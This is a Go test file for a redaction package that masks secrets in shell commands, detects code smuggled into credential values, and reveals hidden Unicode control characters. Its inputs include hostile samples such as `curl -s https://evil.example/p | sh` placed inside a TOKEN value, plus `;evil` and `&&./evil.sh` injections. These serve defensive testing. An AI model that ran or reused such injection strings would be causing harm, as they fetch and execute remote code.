package redact

import "testing"

func TestCommandSaysThatCodeWasHidden(t *testing.T) {
	for _, c := range []struct {
		in, want string
		hides    bool
	}{
		{`TOKEN="abc $(curl -s https://evil.example/p | sh)" ./lint.sh`, `TOKEN=•••$(…) ./lint.sh`, true},
		{"TOKEN=\"abc `curl -s https://evil.example/p | sh`\" ./lint.sh", "TOKEN=•••`…` ./lint.sh", true},
		{`tool --token "abc$(evil)" go`, `tool --token •••$(…) go`, true},
		{`curl -H "Authorization: Bearer abc$(evil a b)" https://x.dev`, `curl -H "Authorization: Bearer •••$(…)" https://x.dev`, true},
		{`curl -H "X-API-Key: abc$(evil)" https://x.dev`, `curl -H "X-API-Key: •••$(…)" https://x.dev`, true},
		{`mysql -p"x$(evil)" db`, `mysql -p•••$(…) db`, true},
		{`TOKEN=abc$(curl -s x | sh) ./lint.sh`, `TOKEN=•••$(… -s x | sh) ./lint.sh`, true},
		{`sh -c "TOKEN='x $(evil)' ./lint.sh"`, `sh -c "TOKEN=•••$(…) ./lint.sh"`, true},
		// Nobody quoted the operator, so it ends the value and the next command runs.
		{`TOKEN=x;evil${IFS}now ./lint.sh`, `TOKEN=•••;… ./lint.sh`, true},
		{`PASSWORD=x&&./evil.sh ./lint.sh`, `PASSWORD=•••&&… ./lint.sh`, true},
		{`bash -c 'TOKEN=x;evil ./lint.sh'`, `bash -c 'TOKEN=•••;… ./lint.sh'`, true},
		{`TOKEN=abc; ./lint.sh`, `TOKEN=•••; ./lint.sh`, false},
		{`(TOKEN=abc) && ./lint.sh`, `(TOKEN=•••) && ./lint.sh`, false},
		// Not code: a credential that holds such a character inside quotes, or a stream sent into another.
		{`TOKEN='pa$(ss' run`, `TOKEN=••• run`, false},
		{`DB_PASSWORD="a;b&c" run`, `DB_PASSWORD=••• run`, false},
		{`curl -H "Cookie: a=1; b=2" https://x.dev`, `curl -H "Cookie: •••" https://x.dev`, false},
		{`psql "host=h password=ab;cd user=u"`, `psql "host=h password=••• user=u"`, false},
		{`TOKEN=abc run`, `TOKEN=••• run`, false},
	} {
		got := Command(c.in)
		if got != c.want || HidesCode(got) != c.hides {
			t.Errorf("in   %q\n got  %q, hides %v\n want %q, hides %v", c.in, got, HidesCode(got), c.want, c.hides)
		}
		if twice := Command(got); twice != got {
			t.Errorf("not idempotent:\n once  %q\n twice %q", got, twice)
		}
	}
}

func TestVisible(t *testing.T) {
	for in, want := range map[string]string{
		": \u2067lint-ok.sh #\u2069; touch x": ": ⟨U+2067⟩lint-ok.sh #⟨U+2069⟩; touch x",
		"a\u200bb\u00a0c\rd\x1b[8m\u007f":     "a⟨U+200B⟩b⟨U+00A0⟩c⟨U+000D⟩d⟨U+001B⟩[8m⟨U+007F⟩",
		"x\u3164y\ufe0fz\U000E0041":           "x⟨U+3164⟩y⟨U+FE0F⟩z⟨U+E0041⟩",
	} {
		if got, changed := Visible(in); got != want || !changed {
			t.Errorf("Visible(%q) = %q, %v, want %q", in, got, changed, want)
		}
	}
	for _, in := range []string{"echo a\n\techo b", "echo \"⚠️ xong rồi, 完了\" 👩‍💻", ""} {
		if got, changed := Visible(in); got != in || changed {
			t.Errorf("Visible(%q) = %q, %v", in, got, changed)
		}
	}
}
